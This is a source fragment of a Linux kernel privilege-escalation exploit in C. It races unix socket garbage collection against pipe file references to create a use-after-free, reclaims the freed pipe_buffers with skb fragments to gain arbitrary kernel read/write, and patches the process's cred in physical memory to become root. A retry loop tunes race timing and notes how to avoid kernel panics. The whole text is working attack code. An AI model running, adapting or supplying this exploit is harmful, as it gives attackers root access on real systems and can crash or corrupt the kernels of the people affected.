                    printf("[MAIN] no undercount (fifo=%d n=%d leaks=%d full=%d known=%d) code=%d, retrying\n",
                           g_under_fifo, g_under_n, g_under_eof_leaks,
                           full, g_under_c1_known, code);
                    hes_sync();
                    _exit(code);
                }
            }

            /* The chain after the undercount runs in this child; a silent
             * death here used to be indistinguishable from a crash in the
             * race itself, so mark each stage. */
            if (g_stop_after_under) {
                printf("[MAIN] undercount achieved (fifo=%d n=%d leaks=%d); parking child pid=%d to keep undercounted fds alive\n",
                       g_under_fifo, g_under_n, g_under_eof_leaks, (int)getpid());
                hes_sync();
                /* Do NOT exit here: closing the undercounted pipe fds would
                 * fput the same struct file twice and panic.  Parking keeps
                 * the kernel consistent while the result is inspected. */
                for (;;)
                    pause();
            }
            step_mark(30);
            // @step(name="Step 3: Full pipe inode info slots with live entries")
            if (g_file_spam)
                start_file_spam();
            full_pipe_inode_info(&ctx);
            printf("[STEP3] full\n"); fflush(stdout);

            // @step(name="Step 4: Grow pipe_buffers to Order-2 allocation")
            grow_pipe_buffers_to_order_2_page(&ctx);
            printf("[STEP4] grown\n"); fflush(stdout);

            // @step(name="Step 5: Create unix sockets for order-2 page spraying")
            create_unix_sockets_for_order_2_page_spraying(&ctx);
            printf("[STEP5] sockets\n"); fflush(stdout);

            // @step(name="Step 6: Create a pipe for arbitrary KRW via forged pipe buffers")
            create_pipe_for_arbitrary_krw(&ctx);
            printf("[STEP6] krw pipe\n"); fflush(stdout);

            // @step(name="Step 7: Free pipe_buffers of UAF pipe closing it")
            if (!step9_ready_mask() || step9_prep_sync() != 0) {
                printf("[STEP9] helper/payload prep failed (pipe=%llx bufs=%llx slide=%llx ok=%d); parking before Step 7\n",
                       (unsigned long long)g_uaf_pipe_addr,
                       (unsigned long long)g_uaf_bufs_addr,
                       (unsigned long long)g_slide,
                       step9_ready_mask());
                fflush(stdout);
                park_alias_stale();
            }
            step9_arm_helper();
            free_pipe_buffers(&ctx);
            // From here on the freed pipe_inode_info must not be released
            // again; park this child if the chain does not finish.
            g_park_on_fail = 1;
            if (g_alias_early &&
                !alias_pipe_is_ours(ctx.peeked_fds[ctx.peek_count - 1])) {
                printf("[STEP7] alias pipe was reused right after the free, "
                       "abandoning attempt\n");
                park_step9_lost();
            }

            // @step(name="Step 8: Reclaim pipe_buffers with skb fragment of the spray socket")
            reclaim_pipe_buffers_with_skb_fragment(&ctx);

            // @step(name="Step 9: Free skb fragment of the spray socket freeing the pipe_buffers of the UAF pipe")
            free_skb_fragment(&ctx);

            // @step(name="Step 10: Reclaim freed skb fragment with pipe_buffers of the KRW pipe")
            step_mark(100);
            reclaim_skb_fragment_with_pipe_buffers(&ctx);

            // @step(name="Step 11: Add data to the KRW pipe to create a pipe_buffer for leaking")
            step_mark(110);
            fill_pipe_buffers(&ctx);

            // @step(name="Step 12: Find the socket that reclaimed the pipe_buffers and leak pointers")
            step_mark(120);
            find_socket_reclaimed_pipe_buffers(&ctx);
            hes_sync();

            // @step(name="Step 13: Scan physical RAM for our cred and patch it")
            step_mark(130);
            if (!scan_and_patch_cred(&ctx))
                fail_now(&ctx);

            // @step(name="Step 14: Report uid 0 and keep the refs alive")
            privesc_root(&ctx);
            exit(0);
        }

        int status = 0;
        {
            /* A child that never leaves the kernel (a spin on a lock in a
             * reused object) would otherwise leave the parent in waitpid
             * with no output at all.  Poll instead: after 5 s dump the
             * child's kernel stack (it is our own child, so /proc/pid/stack
             * is readable), after 60 s give up on the attempt. */
            long waited_us = 0;
            int dumped = 0;
            pid_t wr;
            for (;;) {
                wr = waitpid(pid, &status, WUNTRACED | WNOHANG);
                if (wr != 0)
                    break;
                if (waited_us == 5000000L && !dumped) {
                    dumped = 1;
                    dump_child_kernel_state(pid);
                }
                if (waited_us >= 300000000L) {
                    printf("[WD] child %d still in the kernel after 300 s, "
                           "abandoning\n", (int)pid);
                    fflush(stdout);
                    return 1;
                }
                usleep(1000);
                waited_us += 1000;
            }
        }
        int reason = g_attempt_reason ? *g_attempt_reason : REASON_NONE;
        if (g_attempt_reason)
            *g_attempt_reason = REASON_NONE;
        int axis_moved = 0;

        if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
            printf("[MAIN] attempt child exited 0 (root chain complete)\n");
            hes_sync();
            return 0;
        }
        if (WIFSTOPPED(status)) {
            // Parked failed attempt: its fds stay open so the kernel never
            // runs the second free_pipe_info()/account_pipe_buffers().
            printf("[MAIN] attempt parked pid=%d reason=%d\n", pid, reason);
            hes_sync();
            if (reason == REASON_CHAIN_LOST) {
                /* A STEP 9-12/13 failure happens after the freed pipe was
                 * consumed: the kernel has already reported a bad page and
                 * the uid's pipe-user-pages counter is garbage, so further
                 * attempts in this boot cannot grow a pipe.  Retrying only
                 * piles more damage on the allocator. */
                printf("[MAIN] chain lost after the order-2 free: pipe "
                       "accounting is poisoned, reboot before retrying\n");
                hes_sync();
                return 1;
            }
            /* Still learn from it: a partial purge means the peek came too
             * late, a copied-but-unfrozen loop means the storm missed. */
            if (reason == REASON_ALIAS_STALE) {
                /* The freed pipe_inode_info slot was taken by someone else
                 * before Step 9.  Step 9 never ran, so nothing was freed
                 * twice; retry with fresh pipes. */
                printf("[MAIN] alias pipe object was reused, retrying\n");
                fflush(stdout);
            } else if (reason == REASON_TOO_LATE) {
                peek_close_ns -= 10000;
                if (peek_close_ns < 0)
                    peek_close_ns = 0;
                printf("[MAIN] too late, peek earlier pc=%ld\n", peek_close_ns);
                fflush(stdout);
            } else if (reason == REASON_NOT_STALLED) {
                burst_nudge();
            }
        } else if (WIFEXITED(status) && WEXITSTATUS(status) == 2) {
            /* Too late: the queue was already gone at the peek.  Move the
             * peek earlier; the burst is armed relative to the peek so it
             * follows automatically.  With a pinned peek_close (step 0) the
             * gc_delay sweep below re-rolls the race instead. */
            if (peek_close_step) {
                peek_close_ns -= 10000;
                if (peek_close_ns < 0)
                    peek_close_ns = 0;
            }
        } else if (WIFEXITED(status) && WEXITSTATUS(status) == 1) {
            /* The get_file() loop was not stalled: sweep the timer storm. */
            burst_nudge();
        } else if (WIFEXITED(status) && WEXITSTATUS(status) == 5) {
            /* The victim queue was not purged: the peek's fdget landed
             * before the GC's dead check, i.e. the peek was early.  Move it
             * later.  This is its own axis, so skip the generic sweep for
             * this attempt.  With a pinned peek_close (step 0) the value is
             * a deliberate choice measured on this device: walking it away
             * after one "early" verdict throws the good setting away and
             * spends the next attempts on pc values that only ever miss. */
            if (peek_close_step > 0) {
                peek_close_ns += peek_close_step;
                if (peek_close_max > peek_close_start &&
                    peek_close_ns > peek_close_max)
                    peek_close_ns = peek_close_start;
            }
            printf("[MAIN] queue not purged (peek early), pc=%ld\n",
                   peek_close_ns);
            fflush(stdout);
            axis_moved = 1;
        } else if (WIFEXITED(status) &&
                   (WEXITSTATUS(status) == 3 || WEXITSTATUS(status) == 4)) {
            /* Two-sided search for the freeze offset: exit 3 means the
             * freeze landed before kmemdup() copied the live list (move it
             * later), exit 4 means the loop had already finished (move it
             * earlier).  Bisect the bracket first, then sample a ladder
             * just above its lower edge, which is where the get_file()
             * loop lives. */
            int early = (WEXITSTATUS(status) == 3);
            if (g_sync_race) {
                /* Sync mode has its own knobs (jittered per attempt when
                 * UNX_SYNC_RAND=1); retry without moving fp_delay. */
                axis_moved = 1;
            } else if (g_burst_n == 0 && fp_delay_step) {
                /* Staggered storm: scm_fp_dup_delay is the freeze
                 * placement.  Exit 3 (the reclaimed list reached
                 * kmemdup()) wants it later, exit 4 (the loop read the
                 * live list) earlier. */
                if (!fp_bisect) {
                    fp_bisect = 1;
                    printf("[MAIN] race window found (gc=%ld pc=%ld), "
                           "bisecting the storm offset\n",
                           gc_delay, peek_close_ns);
                    fflush(stdout);
                }
                scm_fp_dup_delay = freeze_bisect(
                    &fp_lo, &fp_hi, scm_fp_dup_delay, early,
                    fp_delay_step ? fp_delay_step : 2000, fp_floor,
                    fp_delay_max ? fp_delay_max : 64000, &fp_ladder, "fp");
                axis_moved = 1;
                burst_step_done = 1;
            } else if (g_burst_n == 0) {
                /* Pinned fp: let the generic sweep re-roll gc_delay. */
            } else {
            if (!race_frozen) {
                race_frozen = 1;
                printf("[MAIN] race window found (gc=%ld pc=%ld), freezing "
                       "it and searching the burst\n", gc_delay, peek_close_ns);
                fflush(stdout);
            }
            if (early) {
                b_lo = g_burst_at_ns;
                if (b_hi > 0 && b_hi <= b_lo)
                    b_hi = -1;
            } else {
                b_hi = g_burst_at_ns;
                if (b_lo >= 0 && b_lo >= b_hi)
                    b_lo = -1;
            }
            long next;
            if (b_lo >= 0 && b_hi > b_lo && b_hi - b_lo > 3000) {
                next = b_lo + (b_hi - b_lo) / 2;
            } else if (b_lo >= 0 && b_hi > b_lo) {
                static const long ladder[] =
                    {400, 1000, 2000, 3500, 5500, 8000, 12000, 18000, 26000, 36000};
                next = b_lo + ladder[b_ladder++ % 10];
                if (next >= b_hi)
                    next = b_lo + 300;
            } else if (early) {
                next = b_lo + (g_burst_at_step ? g_burst_at_step : 4000);
            } else {
                next = b_hi - (g_burst_at_step ? g_burst_at_step : 4000);
            }
            if (next < 1000)
                next = 1000;
            if (g_burst_at_max && next > g_burst_at_max)
                next = g_burst_at_max;
            printf("[MAIN] burst %s at=%ld -> next=%ld (lo=%ld hi=%ld)\n",
                   early ? "early" : "late", g_burst_at_ns, next, b_lo, b_hi);
            fflush(stdout);
            if (g_burst_at_fix) {
                /* Pin the offset: without an "early" sample the parent
                 * cannot tell "freeze before the loop" from "freeze after
                 * it", so a sweep walks away from a good offset. */
                printf("[MAIN] burst offset pinned at %ld\n", g_burst_at_ns);
                fflush(stdout);
            } else {
                g_burst_at_ns = next;
            }
            burst_step_done = 1;
            }
        }

        if (!race_frozen && !axis_moved) {
            peek_close_ns += peek_close_step;
            if (peek_close_ns > peek_close_max)
                peek_close_ns = peek_close_start;
            if (fp_delay_step && !fp_bisect) {
                scm_fp_dup_delay += fp_delay_step;
                if (scm_fp_dup_delay > fp_delay_max) {
                    scm_fp_dup_delay = fp_delay_start;
                    gc_delay += gc_delay_step;
                    if (gc_delay > gc_delay_max)
                        gc_delay = gc_delay_start;
                }
            } else if (!fp_delay_step && !fp_bisect) {
                gc_delay += gc_delay_step;
                if (gc_delay > gc_delay_max)
                    gc_delay = gc_delay_start;
            }
        }

        if (kworker_delay_step) {
            g_kworker_enter_delay_ns += kworker_delay_step;
            if (g_kworker_enter_delay_ns > kworker_delay_max)
                g_kworker_enter_delay_ns = kworker_delay_start;
        }

        if (g_stall_off_step) {
            g_stall_off_ns += g_stall_off_step;
            if (g_stall_off_ns > g_stall_off_max)
                g_stall_off_ns = g_stall_off_start;
        }

        if (burst_step_done) {
            burst_step_done = 0;
        } else if (race_frozen) {
            /* The desync window is pinned; keep the burst offset until the
             * search moves it. */
        } else if (g_burst_at_step) {
            g_burst_at_ns += g_burst_at_step;
            if (g_burst_at_ns > g_burst_at_max)
                g_burst_at_ns = g_burst_at_start;
        } else if (!g_burst_search) {
            if (g_burst_at_ns < 4000) g_burst_at_ns = 4000;
            if (g_burst_at_ns > 6250) g_burst_at_ns = 4000;
        }
    }

    return 1;
}
